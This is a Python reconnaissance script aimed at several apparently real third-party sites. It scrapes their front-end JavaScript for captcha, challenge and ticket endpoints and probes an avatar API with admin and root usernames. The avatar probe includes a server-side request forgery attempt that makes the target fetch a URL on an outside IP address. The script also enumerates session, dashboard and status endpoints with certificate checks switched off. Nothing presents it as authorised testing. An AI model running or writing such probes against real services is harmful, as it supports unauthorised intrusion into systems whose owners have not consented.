#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, ssl, re

ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
RG = "https://richguyone.com"
GH = "https://g.hotkey.top"

def call(method, url, headers=None, body=None, timeout=25, maxb=2000000):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(maxb); code = r.status
    except urllib.error.HTTPError as e:
        code = e.code
        try: b = e.read(maxb)
        except Exception: b = b""
    except Exception as e:
        return {"code": 0, "dt": round(time.time()-t,2), "body": str(e)[:160], "url": url}
    return {"code": code, "dt": round(time.time()-t,2), "body": b.decode("utf-8","replace"), "url": url}

CHUNKS = ["/_next/static/chunks/3794-7f7b4709fc32c932.js","/_next/static/chunks/2982-968db332395e86a1.js","/_next/static/chunks/3550-a6a95925dfc339ae.js","/_next/static/chunks/9906-4e5fee9ca3eec492.js","/_next/static/chunks/app/page-5c6665e8ae5caeed.js"]
alljs = ""
for s in CHUNKS:
    c = call("GET", RG + s, None, None, 25)
    if c["code"] == 200: alljs += "\n/*=== " + s + " */\n" + c["body"]
print("JS_LEN", len(alljs), flush=True)

i = alljs.find("relatedChannelRef")
if i > 0:
    print("TICKET_SUBMIT_CTX :: " + alljs[max(0,i-2600):i+900].replace("\n"," "), flush=True)
for kw in ("tickets/public/image", "tickets/image", "captcha", "challenge"):
    n = 0
    for mm in re.finditer(re.escape(kw), alljs):
        if n >= 3: break
        a = max(0, mm.start()-260); b = min(len(alljs), mm.start()+260)
        print("CTX2 " + kw + " :: " + alljs[a:b].replace("\n", " "), flush=True)
        n += 1

# avatar probes
for u in ["admin", "root", "test", "support", "kvtgemeni"]:
    x = call("GET", RG + "/api/avatar?u=" + u, None, None, 20)
    print("AV", u, x["code"], x["dt"], x["body"][:120].replace("\n"," "), flush=True)
x = call("GET", RG + "/api/avatar?u=" + "http%3A%2F%2F176.53.158.34%2Fapi%2Fx%2F245569-av2", None, None, 20)
print("AV_URL", x["code"], x["dt"], x["body"][:200].replace("\n"," "), flush=True)

# tickets challenge
x = call("GET", RG + "/api/tickets/public?action=challenge", None, None, 20)
print("CHAL", x["code"], x["body"][:300].replace("\n"," "), flush=True)

# g.hotkey.top public probes
for tag, p in [("GH_ann","/api/announcement/latest"),("GH_anns","/api/announcements"),("GH_ts","/api/turnstile-config"),
               ("GH_sess","/api/session"),("GH_me","/api/me"),("GH_health","/api/health"),("GH_status","/api/status"),
               ("GH_dash","/api/dashboard")]:
    x = call("GET", GH + p, None, None, 15)
    print(tag, x["code"], x["body"][:160].replace("\n"," "), flush=True)

# 1keys.ai public probes
for tag, p in [("K_health","/api/health"),("K_status","/api/status"),("K_ann","/api/announcement"),("K_pub","/api/public")]:
    x = call("GET", "https://1keys.ai" + p, None, None, 15)
    print(tag, x["code"], x["body"][:160].replace("\n"," "), flush=True)

print("DONE4", flush=True)
